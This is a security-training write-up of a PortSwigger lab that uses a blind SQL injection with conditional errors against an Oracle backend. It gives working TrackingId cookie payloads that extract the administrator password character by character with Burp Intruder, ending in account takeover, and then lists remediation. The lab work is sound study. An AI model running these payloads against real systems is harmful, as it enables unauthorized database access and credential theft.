# SQLI-012: Blind SQL injection with conditional errors

**Author:** Badal Singh
**Date:** 24/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** Blind SQL injection with conditional errors

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-012 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, automatable via Burp Intruder, no filtering observed |
| CVSS 3.1 | 9.8, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected asset | `GET /` on the shop application (`TrackingId` cookie) |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `TrackingId` cookie is concatenated directly into a SQL query without parameterization. This is a second blind injection point (compare SQLI-011), but the oracle here is different: rather than a UI element toggling on and off, a deliberately triggered database error (division by zero) surfaces as an HTTP `500 Internal Server Error`, while a false condition returns the page normally. This is detectable independently of any specific page content, which also makes it a useful technique for confirming that a suspected injection point is genuinely being parsed as SQL rather than producing an unrelated application error.

The underlying query is most likely of this form:

```sql
SELECT TrackingId FROM tracking WHERE TrackingId = '<cookie>'
```

## Steps to reproduce

1. Append a single quotation mark to the cookie, `TrackingId=xyz'`. This produces an error, suggesting unescaped input reaches a query.
2. Append a second quotation mark, `TrackingId=xyz''`, which closes the string literal correctly and removes the error. This confirms the error in step 1 is caused by an unclosed quote, not an unrelated bug.
3. Confirm the error is a genuine SQL syntax error (rather than some other application error) by injecting a syntactically valid subquery. `TrackingId=xyz'||(SELECT '')||'` still errors, but `TrackingId=xyz'||(SELECT '' FROM dual)||'` succeeds — the need for an explicit table name (`dual`) in a `SELECT` with no real source table indicates an Oracle backend.
4. Confirm the error can be triggered conditionally: `TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` causes a `500 Internal Server Error` (division by zero), as the `1=1` branch is always taken. See Figure 1.
5. `TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` returns the page normally, since the always-false condition skips the division by zero. This confirms a working conditional error oracle. See Figure 2.
6. Confirm the existence of an `administrator` user: `TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'` errors, i.e. true.
7. Determine the password length by incrementing a `LENGTH(password)>N` condition (wrapped in the same `CASE ... TO_CHAR(1/0)` construct) until the response stops erroring:
   `TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>N THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
   The password length was confirmed as 20 characters.
8. Extract the password one character at a time using Burp Intruder, with a cluster bomb/character-position attack against the payload:
   `TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
   with the position (`1`) and the test character (`'a'`) as Intruder payload positions, and the HTTP `500` status code set as the grep-match condition to flag true (error) responses automatically.
9. Repeating across all 20 character positions recovered the full administrator password: `dcb2pg3yl9qp5hadrmbz`.
10. Logged in as `administrator` using the recovered password, confirming full account takeover. The lab was marked solved. See Figure 3.

## Impact

An unauthenticated attacker can use this conditional-error oracle to extract arbitrary data from the database one character at a time, using nothing more than the presence or absence of an HTTP `500` response. Demonstrated here, this recovered the `administrator` account's password in full, and the recovered credentials were used to log in as that account, confirming full account takeover of the highest-privilege user. The risk is rated High/Critical-adjacent (CVSS 9.8) and should be treated with the same urgency as the direct authentication bypass in SQLI-002, since the practical outcome — unauthenticated admin access — is identical; only the path to it differs.

The same secondary issue observed in prior findings applies here: passwords are stored in cleartext rather than hashed (recoverable character-by-character via a conditional-error oracle), compounding the severity of this finding independently of the injection vulnerability itself.

A conditional-error oracle is also harder to spot via casual testing than the UI-based oracle in SQLI-011, since it does not depend on any specific rendered content and will work against any endpoint that reflects server errors as a distinct HTTP status, but it is equally automatable at scale with a tool such as Burp Intruder, as demonstrated here.

## Evidence

![Figure 1: Request with an always-true conditional error payload appended to TrackingId, response showing HTTP 500 Internal Server Error (session cookie redacted)](evidence/sqli-lab12-true.png)

*Figure 1: Request with `TrackingId=...'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'`, confirming the true-condition baseline via a `500 Internal Server Error` response. Session cookie redacted.*

![Figure 2: Request with an always-false conditional error payload appended to TrackingId, response rendering the shop page normally with no error (session cookie redacted)](evidence/sqli-lab12-false.png)

*Figure 2: Request with `TrackingId=...'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'`, confirming the false-condition baseline — the page renders normally with no error. Session cookie redacted.*

![Figure 3: My Account page after logging in with the extracted administrator password, confirming account takeover and lab completion](evidence/sqli-lab12-poc.png)

*Figure 3: "My Account" page reached after logging in as `administrator` with the password recovered via the conditional-error oracle, with the lab marked Solved.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot alter the query's logical structure or trigger conditional database errors.
- **Defense in depth:**
  - Suppress verbose or generic `500` error pages in production; return a uniform error response that does not distinguish application errors from database errors.
  - Apply least-privilege database accounts: the application's database user should not have read access to tables it does not need at runtime.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext — this limits the damage of extraction even if an injection point is later found.
  - Rate-limit and monitor for high volumes of near-identical requests differing only in cookie value, or for anomalous spikes in `500` responses from a single client, which are characteristic of automated blind SQLi extraction.
  - Enforce password rotation and forced re-authentication for all affected accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw request

Session cookie redacted.

```http
GET /filter?category=Gifts HTTP/2
Host: 0a54002c0349baa4826c3020008f00ef.web-security-academy.net
Cookie: TrackingId=mdfgjHEWD4xuaU0b'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'; session=[REDACTED]
Referer: https://0a54002c0349baa4826c3020008f00ef.web-security-academy.net/filter?category=Gifts
```
